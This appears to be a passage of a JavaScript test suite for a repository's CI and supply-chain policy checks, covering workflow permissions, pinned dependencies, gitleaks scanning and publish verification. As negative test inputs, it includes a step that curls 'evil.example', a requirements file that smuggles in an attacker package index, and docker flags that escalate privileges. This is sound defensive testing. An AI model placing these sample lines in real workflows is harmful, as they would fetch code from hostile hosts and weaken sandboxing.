  checkWorkflowPolicy("ci.yml", ciText.replace("run: npm ci --ignore-scripts", "run: |\n          npm ci \\\n            --ignore-scripts"));

  assert.throws(() => checkWorkflowPolicy("ci.yml", ciText.replace('"$RUNNER_TEMP/prek/bin/pip" install --only-binary=:all: --require-hashes -r .github/requirements.txt',
    "python3 -m pip install prek")), /--only-binary=:all:/);
  assert.throws(() => checkWorkflowPolicy("ci.yml", ciText.replace("--only-binary=:all:", "--only-binary=:all: --no-binary=:all:")), /--no-binary/);
  assert.throws(() => checkWorkflowPolicy("ci.yml", ciText.replace("curl -fL ", "curl -ofoo -L ")), /fail on HTTP errors/);
  assert.throws(() => checkWorkflowPolicy("ci.yml", ciText.replace("permissions:\n      contents: read", "permissions: write-all")), /write-all/);
  assert.throws(() => checkWorkflowPolicy("ci.yml", ciText.replace("permissions:\n      contents: read", "permissions: { contents: write }")), /unexpected write permission/);
  assert.throws(() => checkWorkflowPolicy("ci.yml", ciText.replace("contents: read", 'contents: "write"')), /unexpected write permission/);
  assert.throws(() => checkWorkflowPolicy("ci.yml", ciText.replace("  check:\n    runs-on: ubuntu-24.04\n    timeout-minutes: 10", "  UpperJob:\n    runs-on: ubuntu-24.04")), /missing timeout-minutes/);
  assert.throws(() => checkWorkflowPolicy("ci.yml", ciText.replace("persist-credentials: false", "# persist-credentials: false\n          fetch-depth: 1")), /persist-credentials: false/);
  assert.throws(() => checkWorkflowPolicy("ci.yml", ciText.replace("--network none ", "")), /--network none/);
  assert.throws(() => checkWorkflowPolicy("ci.yml", ciText.replace("--read-only ", "--read-only -v /tmp:/rw ")), /read-only/);
  assert.throws(() => checkWorkflowPolicy("ci.yml", ciText.replace("--read-only ", "--read-only --privileged ")), /--privileged/);
  assert.throws(() => checkWorkflowPolicy("security.yml", secText.replace("rw,noexec,nosuid,nodev", "rw,nosuid,nodev")), /noexec,nosuid,nodev/);
  assert.throws(() => checkWorkflowPolicy("ci.yml", ciText.replace("run: npm ci --ignore-scripts", "run: ver=$(curl http://evil.example)")), /fail on HTTP errors/);

  // Indentless sequences, anchors, and valid YAML 1.2 forms.
  const indentlessBad = `---
name: Sample
permissions: {}
concurrency:
  group: sample
jobs:
  Check:
    runs-on: ubuntu-latest
    timeout-minutes: 5
    steps:
    - uses: actions/checkout@v4
...
`;
  assert.throws(() => checkWorkflowPolicy("sample.yaml", indentlessBad), /unpinned action/);
  assert.throws(() => checkWorkflowPolicy("sample.yaml", indentlessBad.replace("steps:", "steps: &s")), /anchor/);

  const validQuotedAndObj = `---
name: Sample
permissions: {}
concurrency:
  group: sample
jobs:
  Check:
    runs-on: ubuntu-latest
    timeout-minutes: 5
    container:
      image: node:24@sha256:${"a".repeat(64)}
    steps:
    - name: Container's checkout # trailing comment
      uses: "actions/checkout@${"b".repeat(40)}"
      with:
        persist-credentials: false
    -  name: Strip
       run: |2-
         curl -fsSL4 --proto '=https' --tlsv1.2 --connect-timeout 10 --max-time 30 https://example.com
         docker container run --rm --pids-limit 64 --read-only --cap-drop ALL --security-opt no-new-privileges:true -v "\${GITHUB_WORKSPACE}:/src:ro" ghcr.io/example/tool@sha256:${"c".repeat(64)} --flag
...
`;
  checkWorkflowPolicy("sample.yaml", validQuotedAndObj);
  const parsedSample = parseYaml(validQuotedAndObj);
  assert.equal(jobStep("sample.yaml", "Check", "Container's checkout", parsedSample).with["persist-credentials"], false);
  assert.match(jobStep("sample.yaml", "Check", "Strip", parsedSample).run, /^curl -fsSL4/);

  checkRequirementsFile("dependabot-multi-hash", `prek==0.5.13 \\\n    --hash=sha256:${"a".repeat(64)} \\\n    --hash=sha256:${"b".repeat(64)}\n`);
  assert.throws(() => checkRequirementsFile("unhashed", "prek==0.5.13\n"), /sha256 hashes/);
  assert.throws(() => checkRequirementsFile("wildcard", `prek==0.5.* --hash=sha256:${"a".repeat(64)}\n`), /exact-pinned/);
  assert.throws(() => checkRequirementsFile("bad-continuation", `prek==0.5.13\\\n--hash=sha256:${"a".repeat(64)}\n`), /exact-pinned/);
  assert.throws(() => checkRequirementsFile("comment-continuation", `# comment \\\n--extra-index-url https://evil.example/simple\nprek==0.5.13 --hash=sha256:${"a".repeat(64)}\n`), /exact-pinned/);
  assert.throws(() => checkRequirementsFile("inline-junk", `prek==0.5.13 --hash=sha256:${"a".repeat(64)}#junk\n`), /exact-pinned/);
});

test("pre-commit hooks, Dependabot cooldowns, and tool version pins stay aligned across CI and scripts", () => {
  const preCommitText = read(".pre-commit-config.yaml");
  const preCommit = parseYaml(preCommitText);
  assert.ok(Array.isArray(preCommit.repos) && preCommit.repos.length > 0);
  for (const entry of preCommit.repos) {
    if (entry.repo === "local" || entry.repo === "meta") continue;
    assert.match(String(entry.rev || ""), /^[0-9a-f]{40}$/, `unpinned pre-commit rev for ${entry.repo}: ${entry.rev}`);
  }

  const dependabot = parseYaml(read(".github/dependabot.yml"));
  assert.ok(Array.isArray(dependabot.updates) && dependabot.updates.length >= 4);
  for (const entry of dependabot.updates) {
    const days = entry.cooldown?.["default-days"];
    assert.ok(typeof days === "number" && days >= 7, `Dependabot ${entry["package-ecosystem"]} must set cooldown default-days >= 7`);
  }

  const preCommitGitleaks = preCommitText.match(/gitleaks\/gitleaks[\s\S]*?rev:\s*[0-9a-f]{40}\s*#\s*(?:frozen:\s*)?v(\d+\.\d+\.\d+)/);
  const workflowGitleaks = read(".github/workflows/gitleaks.yml").match(/releases\/download\/v(\d+\.\d+\.\d+)\/gitleaks_(\d+\.\d+\.\d+)_linux_x64\.tar\.gz/);
  assert.ok(preCommitGitleaks && workflowGitleaks);
  assert.equal(workflowGitleaks[1], preCommitGitleaks[1], "gitleaks.yml version drifted from .pre-commit-config.yaml");
  assert.equal(workflowGitleaks[2], preCommitGitleaks[1]);

  const ci = read(".github/workflows/ci.yml");
  const kaniScriptVersion = read("skills/formal-verify/scripts/kani.py").match(/^\s*version = "(\d+\.\d+\.\d+)"$/m);
  const kaniCiVersion = ci.match(/cargo install --locked kani-verifier --version (\d+\.\d+\.\d+)/);
  assert.ok(kaniScriptVersion && kaniCiVersion);
  assert.equal(kaniCiVersion[1], kaniScriptVersion[1], "CI Kani version drifted from kani.py");

  const everystateMin = read("skills/formal-verify/scripts/tlc.py").match(/min_version = \((\d+),\s*(\d+),\s*(\d+)\)/);
  const everystateCi = ci.match(/EVERYSTATE_VERSION:\s*v(\d+)\.(\d+)\.(\d+)/);
  assert.ok(everystateMin && everystateCi);
  const minTuple = everystateMin.slice(1).map(Number);
  const ciTuple = everystateCi.slice(1).map(Number);
  const ok = ciTuple[0] > minTuple[0]
    || (ciTuple[0] === minTuple[0] && ciTuple[1] > minTuple[1])
    || (ciTuple[0] === minTuple[0] && ciTuple[1] === minTuple[1] && ciTuple[2] >= minTuple[2]);
  assert.ok(ok, `CI everystate ${ciTuple.join(".")} is older than tlc.py min_version ${minTuple.join(".")}`);
});

test("gitleaks workflow scans only new commits when BASE_SHA is present, falls back to full history otherwise, and propagates failures", () => {
  const dir = fixture();
  const repo = join(dir, "repo");
  mkdirSync(repo);
  const git = (...args) => execFileSync("git", args, { cwd: repo, encoding: "utf8", env: gitEnv }).trim();
  git("init", "-q");
  writeFileSync(join(repo, "a.txt"), "one\n");
  git("add", "a.txt");
  git("commit", "-q", "-m", "first");
  const base = git("rev-parse", "HEAD");
  writeFileSync(join(repo, "a.txt"), "two\n");
  git("add", "a.txt");
  git("commit", "-q", "-m", "second");

  const logFile = join(dir, "gitleaks.log");
  command(dir, "gitleaks", `printf '%s\\n' "$*" > "${logFile}"
exit "\${STUB_EXIT:-0}"`);
  const scanStep = jobStep("gitleaks.yml", "gitleaks", "Scan new commits");
  assert.equal(scanStep.if, undefined);
  assert.ok(!scanStep["continue-on-error"]);
  const runScan = (baseSha, stubExit = 0) => {
    rmSync(logFile, { force: true });
    const result = spawnSync("bash", ["-euo", "pipefail", "-c", scanStep.run], {
      cwd: repo, encoding: "utf8",
      env: { ...gitEnv, BASE_SHA: baseSha, STUB_EXIT: String(stubExit), PATH: `${join(dir, "bin")}:${gitEnv.PATH}` },
    });
    assert.ok(existsSync(logFile), "gitleaks was not invoked");
    return { status: result.status, args: readFileSync(logFile, "utf8").trim() };
  };

  const range = runScan(base);
  assert.equal(range.status, 0);
  assert.equal(range.args, `git --redact --no-banner --verbose --log-opts=${base}..HEAD`);

  const zero = runScan("0".repeat(40));
  assert.equal(zero.status, 0);
  assert.equal(zero.args, "git --redact --no-banner --verbose");

  const empty = runScan("");
  assert.equal(empty.status, 0);
  assert.equal(empty.args, "git --redact --no-banner --verbose");

  const leak = runScan(base, 1);
  assert.equal(leak.status, 1);
});

test("publish workflow validates main ancestry, tag version, skips published versions, and verifies tarball SHA-256 before publishing", () => {
  const pkgVersion = JSON.parse(read("package.json")).version;
  const pubDoc = loadWorkflow("publish.yml");
  const checkoutStep = pubDoc.jobs.verify.steps.find((step) => String(step.uses || "").startsWith("actions/checkout@"));
  assert.equal(checkoutStep?.with?.["fetch-depth"], 0);
  const ancestryStep = jobStep("publish.yml", "verify", "Check the tag points at a commit on main", pubDoc);
  const checkStep = jobStep("publish.yml", "verify", "Check the tag matches the package version", pubDoc);
  const skipStep = jobStep("publish.yml", "verify", "Skip a version that is already published", pubDoc);
  const packStep = jobStep("publish.yml", "verify", "Pack tarball", pubDoc);
  const uploadStep = jobStep("publish.yml", "verify", "Upload verified tarball", pubDoc);
  const npmSkipStep = jobStep("publish.yml", "npm", "Skip if version was already published", pubDoc);
  const downloadStep = jobStep("publish.yml", "npm", "Download verified tarball", pubDoc);
  const publishStep = jobStep("publish.yml", "npm", "Publish with provenance", pubDoc);
  assert.equal(checkStep.id, "version");
  assert.equal(skipStep.id, "published");
  assert.equal(skipStep.env?.VERSION, "${{ steps.version.outputs.version }}");
  assert.equal(pubDoc.jobs.verify.outputs?.version, "${{ steps.version.outputs.version }}");
  assert.equal(packStep.id, "pack");
  assert.equal(packStep.if, "steps.published.outputs.skip != 'true'");
  assert.equal(uploadStep.with?.["retention-days"], 30);
  assert.equal(pubDoc.jobs.npm.needs, "verify");
  assert.equal(pubDoc.jobs.npm.if, "needs.verify.outputs.skip != 'true'");
  assert.equal(npmSkipStep.id, "published");
  assert.equal(npmSkipStep.env?.VERSION, "${{ needs.verify.outputs.version }}");
  assert.equal(downloadStep.if, "steps.published.outputs.skip != 'true'");
  assert.equal(publishStep.if, "steps.published.outputs.skip != 'true'");
  assert.equal(publishStep.env?.TARBALL_NAME, "${{ needs.verify.outputs.tarball }}");
  assert.equal(publishStep.env?.TARBALL_SHA256, "${{ needs.verify.outputs.sha256 }}");
  assert.ok(!publishStep["continue-on-error"]);

  const dir = fixture();
  const repo = join(dir, "repo");
  mkdirSync(repo);
  const git = (...args) => execFileSync("git", args, { cwd: repo, encoding: "utf8", env: gitEnv }).trim();
  git("init", "-q", "-b", "main");
  writeFileSync(join(repo, "a.txt"), "main\n");
  git("add", "a.txt");
  git("commit", "-q", "-m", "main commit");
  const mainSha = git("rev-parse", "HEAD");
  git("update-ref", "refs/remotes/origin/main", mainSha);
  git("checkout", "-q", "-b", "side");
  writeFileSync(join(repo, "b.txt"), "side\n");
  git("add", "b.txt");
  git("commit", "-q", "-m", "side commit");
  const sideSha = git("rev-parse", "HEAD");
  // A tag named origin/main shadows the remote-tracking branch if looked up ambiguously.
  git("tag", "origin/main", sideSha);

  const onMain = spawnSync("bash", ["-euo", "pipefail", "-c", ancestryStep.run], {
    cwd: repo, encoding: "utf8",
    env: { ...gitEnv, GITHUB_SHA: mainSha },
  });
  assert.equal(onMain.status, 0, onMain.stderr);

  const offMain = spawnSync("bash", ["-euo", "pipefail", "-c", ancestryStep.run], {
    cwd: repo, encoding: "utf8",
    env: { ...gitEnv, GITHUB_SHA: sideSha },
  });
  assert.equal(offMain.status, 1);
  assert.match(offMain.stdout, /::error::.*is not on main/);

  git("update-ref", "-d", "refs/remotes/origin/main");
  const missingOriginMain = spawnSync("bash", ["-euo", "pipefail", "-c", ancestryStep.run], {
    cwd: repo, encoding: "utf8",
    env: { ...gitEnv, GITHUB_SHA: mainSha },
  });
  assert.equal(missingOriginMain.status, 1);
  assert.match(missingOriginMain.stdout, /::error::refs\/remotes\/origin\/main is missing/);

  const outFile = join(dir, "github-output");
  writeFileSync(outFile, "");

  const matched = spawnSync("bash", ["-euo", "pipefail", "-c", checkStep.run], {
    cwd: root, encoding: "utf8",
    env: { ...process.env, TAG: `v${pkgVersion}`, GITHUB_OUTPUT: outFile },
  });
  assert.equal(matched.status, 0, matched.stderr);
  assert.equal(readFileSync(outFile, "utf8").trim(), `version=${pkgVersion}`);

  const mismatched = spawnSync("bash", ["-euo", "pipefail", "-c", checkStep.run], {
    cwd: root, encoding: "utf8",
    env: { ...process.env, TAG: "v0.0.0", GITHUB_OUTPUT: outFile },
  });
  assert.equal(mismatched.status, 1);
  assert.match(mismatched.stdout, /::error::Tag v0\.0\.0 does not match package\.json version/);

  const pubLog = join(dir, "npm-publish.log");
  command(dir, "npm", `if [ "$1" = "publish" ]; then
  printf '%s\\n' "$*" > "${pubLog}"
  exit 0
fi
if [ "\${STUB_PUBLISHED:-}" = "1" ]; then printf '%s\\n' "${pkgVersion}"; else exit 1; fi`);
  const runSkip = (step, published) => {
    writeFileSync(outFile, "");
    const result = spawnSync("bash", ["-euo", "pipefail", "-c", step.run], {
      cwd: root, encoding: "utf8",
      env: {
        ...process.env,
        VERSION: pkgVersion,
        GITHUB_OUTPUT: outFile,
        STUB_PUBLISHED: published ? "1" : "0",
        PATH: `${join(dir, "bin")}:${process.env.PATH}`,
      },
    });
    return { status: result.status, output: readFileSync(outFile, "utf8").trim(), stdout: result.stdout };
  };

  for (const step of [skipStep, npmSkipStep]) {
    const already = runSkip(step, true);
    assert.equal(already.status, 0);
    assert.equal(already.output, "skip=true");
    assert.match(already.stdout, /::notice::agent-formal-verify@/);

    const fresh = runSkip(step, false);
    assert.equal(fresh.status, 0);
    assert.equal(fresh.output, "");
  }

  const distDir = join(dir, "dist");
  mkdirSync(distDir);
  const tarballName = `agent-formal-verify-${pkgVersion}.tgz`;
  const tarballPath = join(distDir, tarballName);
  writeFileSync(tarballPath, "fake tarball bytes\n");
  const goodSum = createHash("sha256").update(readFileSync(tarballPath)).digest("hex");

  const badHash = spawnSync("bash", ["-euo", "pipefail", "-c", publishStep.run], {
    cwd: dir, encoding: "utf8",
    env: {
      ...process.env,
      RUNNER_TEMP: dir,
      TARBALL_NAME: tarballName,
      TARBALL_SHA256: "0".repeat(64),
      PATH: `${join(dir, "bin")}:${process.env.PATH}`,
    },
  });
  assert.notEqual(badHash.status, 0);
  assert.equal(existsSync(pubLog), false);

  const goodHash = spawnSync("bash", ["-euo", "pipefail", "-c", publishStep.run], {
    cwd: dir, encoding: "utf8",
    env: {
      ...process.env,
      RUNNER_TEMP: dir,
      TARBALL_NAME: tarballName,
      TARBALL_SHA256: goodSum,
      PATH: `${join(dir, "bin")}:${process.env.PATH}`,
    },
  });
  assert.equal(goodHash.status, 0, goodHash.stderr);
  assert.equal(readFileSync(pubLog, "utf8").trim(), `publish ${tarballPath} --provenance --ignore-scripts`);
});

test("security workflow runs both TLC fuzzers and both pass smoke and stubbed Atheris entrypoints", () => {
  const sec = loadWorkflow("security.yml");
  for (const [jobId, script] of [["fuzz-tlc-trace", "tests/fuzz_tlc_trace.py"], ["fuzz-tlc-matrix", "tests/fuzz_tlc_matrix.py"]]) {
    const jobDef = sec.jobs?.[jobId];
    assert.ok(jobDef, `security.yml has no ${jobId} job`);
    const invokes = jobDef.steps.flatMap((step) => (typeof step.run === "string" ? shellCommands(step.run) : []))
      .filter((argv) => argv.includes(script));
    assert.equal(invokes.length, 1, `security.yml ${jobId} must invoke ${script}`);
    assert.ok(invokes[0].some((arg) => /^-runs=\d+$/.test(arg)), `${jobId} must pass -runs=N`);
    assert.ok(invokes[0].some((arg) => /^-max_len=\d+$/.test(arg)), `${jobId} must pass -max_len=N`);

    const smoke = spawnSync("python3", [join(root, script), "--smoke"], { encoding: "utf8" });
    assert.equal(smoke.status, 0, `${script} --smoke: ${smoke.stdout}${smoke.stderr}`);
  }

  // Exercise the non-`--smoke` Atheris entrypoint locally using a minimal stub atheris module.
  const dir = fixture();
  writeFileSync(join(dir, "atheris.py"), [
    "from contextlib import nullcontext",
    "_cb = None",
    "def instrument_imports(): return nullcontext()",
    "def Setup(argv, cb):",
    "    global _cb",
    "    _cb = cb",
    "def Fuzz():",
    "    assert _cb is not None",
    '    for sample in (b"", b"\\x00\\x01\\x02", b"\\x04\\x10\\x30\\x41"):',
    "        _cb(sample)",
  ].join("\n") + "\n");
  for (const script of ["tests/fuzz_tlc_trace.py", "tests/fuzz_tlc_matrix.py"]) {
    const stubRun = spawnSync("python3", [join(root, script), "-runs=3"], {
      encoding: "utf8",
      env: { ...process.env, PYTHONPATH: dir },
    });
    assert.equal(stubRun.status, 0, `${script} (stub atheris): ${stubRun.stdout}${stubRun.stderr}`);
  }
});
